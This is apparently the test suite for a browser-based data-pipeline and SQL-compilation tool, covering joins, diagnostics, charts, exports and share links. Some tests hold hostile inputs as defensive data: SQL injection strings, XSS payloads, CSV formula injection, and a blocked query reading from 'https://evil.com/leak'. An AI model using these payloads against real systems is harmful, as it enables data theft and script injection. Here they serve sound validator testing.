import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { DatabaseSync } from 'node:sqlite'
import { card, visibleSteps, wires } from '../src/canvas.ts'
import {
  bodySQL,
  canonicalStepHash,
  classifyCardinality,
  compile,
  connect,
  diagnose,
  inferAxes,
  plots,
  quote,
  resolveChart,
  safeCustomSQL,
  safeExpression,
  schemas,
  topological,
  uniqueRight,
} from '../src/core.ts'
import { demo, getScenario, sample, scenarios } from '../src/demo.ts'
import { captureSnapshot, compareSnapshot } from '../src/diff.ts'
import {
  exportDbtProject,
  exportFriendlySQL,
  exportMarkdownAudit,
  exportPythonPolars,
  rowsToSafeCSV,
} from '../src/exports.ts'
import { drawer } from '../src/inspector.ts'
import { autoLayout, stepDimensions } from '../src/layout.ts'
import { traceColumnLineage } from '../src/lineage.ts'
import { csv, executeLocal, parseJSONRecords } from '../src/local.ts'
import { drawPortable } from '../src/portable-chart.ts'
import { decodeShareHash, encodeShareHash, hasCustomSQL, serializePipeline, validatePipelinePayload } from '../src/share.ts'
import { derivePlot } from '../src/view.ts'

const source = { id: 'a', kind: 'source', label: 'a', cfg: { dataset: 'a' }, inputs: [], x: 0, y: 0 }
const other = { ...source, id: 'b', cfg: { dataset: 'b' } }
const join = { ...source, id: 'ab', kind: 'join', cfg: { mode: 'LEFT', left: 'id', right: 'id' }, inputs: ['a', 'b'] }
const tiny = {
  a: { name: 'a.csv', rows: [{ id: 1, value: 52 }, { id: 2, value: 18 }, { id: 3, value: 7 }] },
  b: { name: 'b.csv', rows: [{ id: 1, tag: 'A' }, { id: 1, tag: 'B' }, { id: 4, tag: 'C' }] },
}
const revenue = r => r.revenue.chartRows.reduce((a, b) => a + b.revenue, 0)

export function install(test) {
  test('topological ordering is stable, visits a shared ancestor once', () => {
    const steps = demo().reverse()
    const order = topological(steps)
    for (const s of steps) for (const id of s.inputs) assert.ok(order.indexOf(s) > order.findIndex(p => p.id === id))
    assert.equal(new Set(order.map(s => s.id)).size, steps.length)
  })

  test('cycle detection rejects edits without mutating the original graph', () => {
    const steps = demo()
    assert.throws(() => connect(steps, 'revenue', 'join', 0), /Cycle/)
    assert.throws(() => connect(steps, 'join', 'join', 1), /Cycle/)
    assert.equal(steps[4].inputs[0], 'enrich')
  })

  test('duplicate IDs, dangling inputs and missing ports are rejected', () => {
    assert.throws(() => topological([source, source]), /Duplicate/)
    assert.throws(() => topological([join]), /Missing input/)
    assert.throws(() => topological([{ ...join, inputs: ['a', ''] }]), /Connect/)
  })

  test('fan-out requires duplicate keys and a real output increase', () => {
    const keys = [{ key: '5', extra: 28, matches: 2 }]
    const base = { left: 100, output: 128, kind: 'join', keys }
    assert.deepEqual(diagnose(base).map(x => x.percent), [28])
    for (const change of [{ output: 100 }, { left: 0 }, { keys: [] }, { kind: 'filter' }]) {
      assert.equal(diagnose({ ...base, ...change }).length, 0)
    }
  })

  test('row loss and left join NULL introduction are distinct signals', () => {
    assert.equal(diagnose({ kind: 'filter', left: 50, output: 20 })[0].percent, 60)
    assert.deepEqual(
      diagnose({ kind: 'join', left: 3, output: 3, unmatched: 2, missing: 0, nullFields: ['tag'] }).map(a => a.kind),
      ['null'],
    )
  })

  test('axis inference prefers time/category over ID, and a measure over ID', () => {
    const f = [
      { name: 'order_id', type: 'BIGINT' },
      { name: 'category', type: 'VARCHAR' },
      { name: 'net', type: 'DECIMAL(10,2)' },
    ]
    assert.deepEqual(inferAxes(f), { x: 'category', y: 'net' })
    assert.equal(inferAxes([...f, { name: 'start', type: 'DATE' }]).x, 'start')
    assert.equal(inferAxes([f[1]]).y, '')
    assert.deepEqual(inferAxes([]), { x: '', y: '' })
    assert.equal(resolveChart({ limit: 9999 }, f).limit, 200)
  })

  test('joins preserve duplicate columns with unique aliases', () => {
    const f = names => names.map(name => ({ name, type: 'INT' }))
    assert.deepEqual(uniqueRight(f(['id', 'id_right']), f(['id', 'sku'])).map(x => x.name), ['id_right2', 'sku'])
  })

  test('SQL escaping and scalar-only derivations', () => {
    assert.equal(quote('a"b'), '"a""b"')
    assert.equal(safeExpression('coalesce("amount", 0) * 1.12'), 'coalesce("amount", 0) * 1.12')
    for (const sql of ['x; drop table x', '(SELECT 1)', 'a,b', 'x --y', 'read_csv(1)']) {
      assert.throws(() => safeExpression(sql))
    }
    const filter = { ...source, kind: 'filter', inputs: ['a'], cfg: { column: 'last name', op: '=', value: "O'Neil" } }
    assert.ok(bodySQL(filter, tiny, {}).includes("O''Neil"))
  })

  test('multi-branch CTE includes both terminals, one per statement', async () => {
    const nodes = [
      source,
      other,
      join,
      { ...join, id: 'filtered', kind: 'filter', inputs: ['a'], cfg: { column: 'value', op: '>', value: '10' } },
    ]
    const { results } = await executeLocal(nodes, tiny)
    const { sql, python } = compile(nodes, tiny, schemas(results))
    assert.equal((sql.match(/WITH "flow_a" AS/g) || []).length, 2)
    assert.match(sql, /LEFT JOIN "flow_b"/)
    assert.match(sql, /SELECT \* FROM "flow_filtered";/)
    assert.match(python, /import duckdb/)
    assert.match(python, /con.sql\(query\).show/)
    const queries = JSON.parse(python.split('queries = ')[1].split('\nfor index')[0])
    assert.equal(queries.join('\n\n'), sql)
  })

  test('selected-node code contains ancestors only', async () => {
    const steps = demo()
    const tables = sample()
    const { results } = await executeLocal(steps, tables)
    const sql = compile(steps, tables, schemas(results), 'enrich').sql
    assert.ok(sql.includes('flow_customers') && !sql.includes('flow_discounts'))
  })

  test('Python export parses as Python with quotes, unicode and backslashes', () => {
    const tables = { a: { name: 'a', rows: [{ s: "O'Neil \\ Québec 🪐\n" }] } }
    const { python } = compile([source], tables, {})
    const pyPolars = exportPythonPolars([source], tables, {})
    const pyBin = process.env.PYTHON || (process.platform === 'win32' ? 'python' : 'python3')
    execFileSync(pyBin, ['-c', 'import ast,sys; ast.parse(sys.stdin.read())'], { input: python })
    execFileSync(pyBin, ['-c', 'import ast,sys; ast.parse(sys.stdin.read())'], { input: pyPolars })
    assert.match(pyPolars, /con\.sql\(query\)\.pl\(\)/)
  })

  test('portable CSV loader handles commas, escaped characters, CRLF and nested newlines', () => {
    assert.deepEqual(csv('x,y\r\n1,"a,b"\r\n2,"line\n""b"""'), [{ x: 1, y: 'a,b' }, { x: 2, y: 'line\n"b"' }])
    assert.throws(() => csv('x,x\n1,2'), /unique/)
    assert.throws(() => csv('x,y\n1'), /field count/)
  })

  test('left, inner, right, full, semi, anti joins and mixed fan-out with dropped keys', async () => {
    for (const [mode, count] of [['LEFT', 4], ['INNER', 2], ['RIGHT', 3], ['FULL', 5], ['SEMI', 1], ['ANTI', 2]]) {
      const step = { ...join, cfg: { ...join.cfg, mode } }
      const { results: r } = await executeLocal([source, other, step], tiny)
      assert.equal(r.ab.count, count)
      if (mode === 'LEFT') assert.deepEqual(r.ab.alerts.map(a => a.kind), ['fan', 'null'])
      if (mode === 'RIGHT') assert.equal(r.ab.alerts[0].percent, 66.67)
    }
  })

  test('demo correction changes both chart and warnings, not source tables', async () => {
    const tables = sample()
    const steps = demo()
    const broken = (await executeLocal(steps, tables)).results
    assert.equal(broken.join.count, 1280)
    assert.equal(broken.join.alerts[0].text, '+28% fan-out')
    assert.equal(broken.join.alerts[0].keys.length, 5)
    assert.equal(broken.join.joinStats.cardinality, '1:N')
    assert.ok(broken.aggregate.alerts.some(a => a.kind === 'inflated'))
    assert.equal(revenue(broken), 128000)

    steps[4].cfg.dedup = true
    const fixed = (await executeLocal(steps, tables)).results
    assert.equal(fixed.join.count, 1000)
    assert.equal(fixed.join.alerts.length, 0)
    assert.equal(fixed.aggregate.alerts.length, 0)
    assert.equal(revenue(fixed), 100000)
    assert.equal(tables.discounts.rows.length, 1280)

    const firstBar = result => {
      const el = { querySelector: () => ({}) }
      drawPortable(el, result.revenue.chartRows, result.revenue.fields, steps[6].cfg)
      return +el.innerHTML.match(/<rect data-point="0"[^>]*height="([0-9.]+)"/)[1]
    }
    assert.ok(firstBar(fixed) < firstBar(broken) * 0.85)
    assert.ok(fixed.revenue.chartRows.every(d => d.revenue < broken.revenue.chartRows.find(b => b.category === d.category).revenue))
    assert.match(compile(steps, tables, schemas(fixed)).sql, /DISTINCT ON/)
  })

  test('portable engine handles filters, derived column, aggregation and pagination', async () => {
    const step = (kind, id, input, cfg) => ({ ...source, kind, id, inputs: [input], cfg })
    const steps = [
      source,
      step('derive', 'tax', 'a', { alias: 'gross', expr: 'value * 2 + 1' }),
      step('filter', 'ok', 'tax', { column: 'gross', op: '>', value: '15' }),
      step('aggregate', 'sum', 'ok', { metric: 'gross', fn: 'SUM', alias: 'total' }),
    ]
    const session = await executeLocal(steps, tiny)
    assert.equal(session.results.sum.rows[0].total, 142)
    assert.equal(session.results.ok.alerts[0].percent, 33.33)
    assert.deepEqual(await session.page('a', 1, 1), [{ id: 2, value: 18 }])
  })

  test('SQL compiled transformation stages execute independently against SQLite compatible fixtures', async () => {
    const graph = demo()
    const tables = sample()
    const { results } = await executeLocal(graph, tables)
    const cols = schemas(results)
    const db = new DatabaseSync(':memory:')
    try {
      for (const [name, t] of Object.entries(tables)) {
        const fields = Object.keys(t.rows[0])
        db.exec('CREATE TABLE ' + quote('input_' + name) + ' (' + fields.map(quote).join(',') + ')')
        const stmt = db.prepare('INSERT INTO ' + quote('input_' + name) + ' VALUES (' + fields.map(() => '?').join(',') + ')')
        for (const row of t.rows) stmt.run(...Object.values(row))
      }
      for (const node of topological(graph)) {
        db.exec('CREATE TEMP TABLE ' + quote('flow_' + node.id) + ' AS ' + bodySQL(node, tables, cols))
      }
      assert.equal(db.prepare('SELECT count(*) n FROM flow_join').get().n, 1280)
      assert.equal(db.prepare('SELECT sum(revenue) n FROM flow_revenue').get().n, 128000)
    } finally {
      db.close()
    }
  })

  test('all six chart types generate actual SVG marks and tooltips data', () => {
    const rows = [{ name: 'A', price: 5 }, { name: 'B', price: 7 }]
    const fields = [{ name: 'name', type: 'VARCHAR' }, { name: 'price', type: 'DOUBLE' }]
    for (const plot of plots) {
      const el = { querySelector: () => ({}) }
      drawPortable(el, rows, fields, { plot })
      assert.match(el.innerHTML, /<svg/)
      assert.match(el.innerHTML, /data-point="1"/)
      assert.equal(derivePlot(rows, fields, { plot }).points[1].value, 7)
    }
  })

  test('inspector, canvas and fan-out warning markup use live values and escape input', async () => {
    const steps = demo()
    const tables = sample()
    const { results: r } = await executeLocal(steps, tables)
    assert.equal(visibleSteps(steps, true).length, 5)
    assert.equal(visibleSteps(steps, false).length, 7)
    assert.match(wires(steps, r, true), /\+28% fan-out/)
    assert.match(drawer(steps[4], steps, tables, r, 'Diagnostics', 0, [], true), /Top offending keys/)
    assert.match(drawer(steps[4], steps, tables, r, 'Preview', 0, r.join.rows, false), /promo_code/)
    assert.ok(!card({ ...steps[0], label: '<script>alert(1)</script>' }, '', r, false).includes('<script>'))
    // XSS hardening on tampered kind / NaN coords
    assert.ok(!card({ ...steps[0], kind: 'source" onmouseover="alert(1)', x: Number.NaN }, '', r, false).includes('onmouseover'))
  })

  // === v2.0 New Modernization Tests ===

  test('v2.0 typed filter literals, multi-rule AND/OR, IN, starts_with, ends_with', async () => {
    const tbl = {
      t: {
        name: 't.csv',
        rows: [
          { id: 1, name: 'Alpha_Pro', score: 90 },
          { id: 2, name: 'Beta_Basic', score: 45 },
          { id: 3, name: 'Alpha_Lite', score: 20 },
          { id: 4, name: 'Gamma_Pro', score: 85 },
        ],
      },
    }
    const src = { id: 's', kind: 'source', label: 't', inputs: [], x: 0, y: 0, cfg: { dataset: 't' } }
    const f1 = {
      id: 'f1',
      kind: 'filter',
      label: 'Multi',
      inputs: ['s'],
      x: 200,
      y: 0,
      cfg: {
        logic: 'OR',
        rules: [
          { column: 'score', op: '>=', value: '85' },
          { column: 'name', op: 'ends_with', value: 'Lite' },
        ],
      },
    }
    const { results } = await executeLocal([src, f1], tbl)
    assert.equal(results.f1.count, 3)
    const sql = bodySQL(f1, tbl, schemas(results))
    // Numeric literal is NOT wrapped in single quotes!
    assert.match(sql, /"score" >= 85/)
    assert.match(sql, /ends_with\(CAST\("name" AS VARCHAR\), 'Lite'\)/)
  })

  test('v2.0 first-class dedup, select, sort, union, and multi-metric aggregate', async () => {
    const tbl = {
      p1: {
        name: 'p1.csv',
        rows: [
          { k: 'A', v: 10, note: 'x' },
          { k: 'A', v: 30, note: 'y' },
          { k: 'B', v: 20, note: 'z' },
        ],
      },
      p2: {
        name: 'p2.csv',
        rows: [{ k: 'C', v: 50, extra: 'new' }],
      },
    }
    const steps = [
      { id: 's1', kind: 'source', label: 'p1', inputs: [], x: 0, y: 0, cfg: { dataset: 'p1' } },
      { id: 's2', kind: 'source', label: 'p2', inputs: [], x: 0, y: 200, cfg: { dataset: 'p2' } },
      { id: 'dd', kind: 'dedup', label: 'Dedup', inputs: ['s1'], x: 250, y: 0, cfg: { keys: ['k'], orderBy: 'v', orderDir: 'DESC' } },
      { id: 'un', kind: 'union', label: 'Union', inputs: ['dd', 's2'], x: 500, y: 50, cfg: { unionMode: 'ALL' } },
      {
        id: 'sel',
        kind: 'select',
        label: 'Select',
        inputs: ['un'],
        x: 750,
        y: 50,
        cfg: {
          columns: [
            { source: 'k', alias: 'grp', included: true },
            { source: 'v', alias: 'val', cast: 'DOUBLE', included: true },
            { source: 'note', included: false },
          ],
        },
      },
      { id: 'srt', kind: 'sort', label: 'Top 2', inputs: ['sel'], x: 1000, y: 50, cfg: { sortBy: [{ column: 'val', dir: 'DESC' }], limit: 2 } },
      {
        id: 'agg',
        kind: 'aggregate',
        label: 'Stats',
        inputs: ['sel'],
        x: 1000,
        y: 250,
        cfg: {
          groups: [],
          metrics: [
            { fn: 'COUNT_DISTINCT', column: 'grp', alias: 'uniq_grp' },
            { fn: 'MEDIAN', column: 'val', alias: 'med_val' },
            { fn: 'STRING_AGG', column: 'grp', alias: 'grp_list' },
          ],
        },
      },
    ]
    const session = await executeLocal(steps, tbl)
    assert.equal(session.results.dd.count, 2)
    assert.equal(session.results.dd.rows.find(r => r.k === 'A').v, 30)
    assert.equal(session.results.un.count, 3)
    assert.deepEqual(session.results.sel.fields.map(f => f.name), ['grp', 'val'])
    assert.deepEqual(session.results.sel.droppedColumns, ['note', 'extra'])
    assert.equal(session.results.srt.count, 2)
    assert.equal(session.results.srt.rows[0].grp, 'C')
    assert.equal(session.results.agg.rows[0].uniq_grp, 3)
    assert.equal(session.results.agg.rows[0].med_val, 30)
    assert.equal(session.results.agg.rows[0].grp_list, 'A, B, C')

    // Verify search & sort queryPage
    const qRes = await session.queryPage('sel', { offset: 0, size: 10, search: 'B', sortCol: 'val', sortDir: 'ASC' })
    assert.equal(qRes.total, 1)
    assert.equal(qRes.rows[0].grp, 'B')
  })

  test('v2.0 sandboxed Custom SQL validator allows read-only SELECT/WITH and blocks dangerous SQL', () => {
    assert.equal(safeCustomSQL('SELECT category, SUM(amount) FROM input GROUP BY 1;'), 'SELECT category, SUM(amount) FROM input GROUP BY 1')
    assert.ok(safeCustomSQL('WITH t AS (SELECT * FROM input) SELECT * FROM t'))
    for (const bad of [
      'DROP TABLE input',
      'SELECT 1; DROP TABLE x',
      "COPY input TO 'evil.csv'",
      "SELECT * FROM read_csv('https://evil.com/leak')",
      'PRAGMA version',
      'ATTACH "x.db"',
      'SELECT * FROM input -- comment',
      'INSERT INTO input VALUES (1)',
    ]) {
      assert.throws(() => safeCustomSQL(bad), /blocked|read-only|SELECT|semicolons|comments/i)
    }
  })

  test('v2.0 empirical cardinality classification and all 3 built-in scenarios', async () => {
    assert.equal(classifyCardinality(10, 10, 10, 10), '1:1')
    assert.equal(classifyCardinality(10, 5, 10, 10), 'N:1')
    assert.equal(classifyCardinality(10, 10, 10, 5), '1:N')
    assert.equal(classifyCardinality(10, 5, 10, 5), 'M:N')

    assert.equal(scenarios.length, 3)
    const saas = getScenario('saas')
    const saasRes = (await executeLocal(saas.steps(), saas.tables())).results
    assert.ok(saasRes.acct_join.alerts.some(a => a.kind === 'null_key'))
    assert.ok(saasRes.orphans.count > 0)

    const funnel = getScenario('funnel')
    const funnelRes = (await executeLocal(funnel.steps(), funnel.tables())).results
    assert.equal(funnelRes.chasm_join.joinStats.cardinality, 'M:N')
    assert.ok(funnelRes.chasm_join.alerts.some(a => a.kind === 'chasm'))
  })

  test('v2.0 4-class column lineage traces source -> passthrough -> derived', async () => {
    const steps = demo()
    const tables = sample()
    const { results } = await executeLocal(steps, tables)
    const trace = traceColumnLineage(steps, results, 'aggregate', 'revenue')
    assert.equal(trace.nodes.orders[0].evolution, 'source')
    assert.equal(trace.nodes.join[0].evolution, 'passthrough')
    assert.equal(trace.nodes.aggregate[0].evolution, 'derived')
    assert.ok(trace.edges.length >= 3)
  })

  test('v2.0 Sugiyama auto-layout produces monotonic non-overlapping coordinates', () => {
    const laidOut = autoLayout(demo(), 'LR')
    const map = new Map(laidOut.map(s => [s.id, s]))
    for (const s of laidOut) {
      for (const inp of s.inputs) {
        if (!inp) continue
        assert.ok(map.get(inp).x < s.x, 'Upstream ' + inp + ' must be left of ' + s.id)
      }
    }
    // Check no two cards overlap
    for (let i = 0; i < laidOut.length; i++) {
      for (let j = i + 1; j < laidOut.length; j++) {
        const a = laidOut[i]
        const b = laidOut[j]
        const sa = stepDimensions(a)
        const sb = stepDimensions(b)
        const overlap = a.x < b.x + sb.w && a.x + sa.w > b.x && a.y < b.y + sb.h && a.y + sa.h > b.y
        assert.equal(overlap, false, 'Nodes ' + a.id + ' and ' + b.id + ' overlap')
      }
    }
  })

  test('v2.0 Before/After diff tracks row deltas, resolved alerts, and revenue shift', async () => {
    const steps = demo()
    const tables = sample()
    const beforeRes = (await executeLocal(steps, tables)).results
    const snap = captureSnapshot(steps, beforeRes, 'Before Fix')
    steps[4].cfg.dedup = true
    const afterRes = (await executeLocal(steps, tables)).results
    const diffs = compareSnapshot(snap, steps, afterRes)
    const joinDiff = diffs.find(d => d.id === 'join')
    const revDiff = diffs.find(d => d.id === 'revenue')
    assert.equal(joinDiff.beforeCount, 1280)
    assert.equal(joinDiff.afterCount, 1000)
    assert.ok(joinDiff.resolvedAlerts.some(t => t.includes('fan-out')))
    assert.equal(revDiff.metricShifts[0].before, 128000)
    assert.equal(revDiff.metricShifts[0].after, 100000)
  })

  test('v2.0 Friendly SQL, dbt v2 data_tests, Markdown Audit, OWASP CSV, and JSON/NDJSON', async () => {
    const steps = demo()
    const tables = sample()
    const { results } = await executeLocal(steps, tables)
    const friendly = exportFriendlySQL(steps, tables, schemas(results))
    assert.match(friendly.sql, /"orders" AS \(/)

    const dbtFiles = exportDbtProject(steps, tables, results, 'Revenue Audit')
    const modelsYaml = dbtFiles.find(f => f.path.endsWith('_marts__models.yml')).content
    assert.match(modelsYaml, /data_tests:/)
    assert.ok(!modelsYaml.includes('\n        tests:'))
    assert.match(modelsYaml, /arguments:/)

    const md = exportMarkdownAudit('Revenue | <script>', steps, tables, results)
    assert.match(md, /```mermaid/)
    assert.ok(!md.includes('<script>'))

    const csvOut = rowsToSafeCSV(
      [{ text: '=CMD()', fullwidth: '＝1+1', neg: -42.5, normal: 'ok' }],
      [
        { name: 'text', type: 'VARCHAR' },
        { name: 'fullwidth', type: 'VARCHAR' },
        { name: 'neg', type: 'DOUBLE' },
        { name: 'normal', type: 'VARCHAR' },
      ],
      true,
    )
    assert.ok(csvOut.includes('"\t=CMD()"'))
    assert.ok(csvOut.includes('"\t＝1+1"'))
    assert.ok(csvOut.includes(',-42.5,'))

    assert.deepEqual(parseJSONRecords('{"a":1,"b":"x"}\n{"a":2,"b":"y"}'), [{ a: 1, b: 'x' }, { a: 2, b: 'y' }])
  })

  test('v2.0 URL-hash sharing round-trip, strict schema validation, and Merkle cache hash stability', async () => {
    const steps = demo()
    const tables = sample()
    const serialized = serializePipeline('Revenue Audit', steps, tables, 'revenue')
    const hash = await encodeShareHash(serialized)
    assert.match(hash, /^#flow=[01]\./)
    const decoded = await decodeShareHash(hash)
    assert.equal(decoded.title, 'Revenue Audit')
    assert.equal(decoded.steps.length, steps.length)
    assert.equal(hasCustomSQL(decoded.steps), false)

    assert.throws(() => validatePipelinePayload({ steps: [{ id: 'x', kind: 'evil_xss', x: 0, y: 0, inputs: [], cfg: {} }] }), /Unsupported node kind/)

    // Moving a node or changing chart palette/title MUST NOT change Merkle SQL cache hash
    const chart = steps[6]
    const h1 = canonicalStepHash(chart, { aggregate: 'abc' })
    const h2 = canonicalStepHash({ ...chart, x: 999, y: 888, label: 'Renamed', cfg: { ...chart.cfg, palette: 'okabe-ito', title: 'New' } }, { aggregate: 'abc' })
    assert.equal(h1, h2)
  })
}
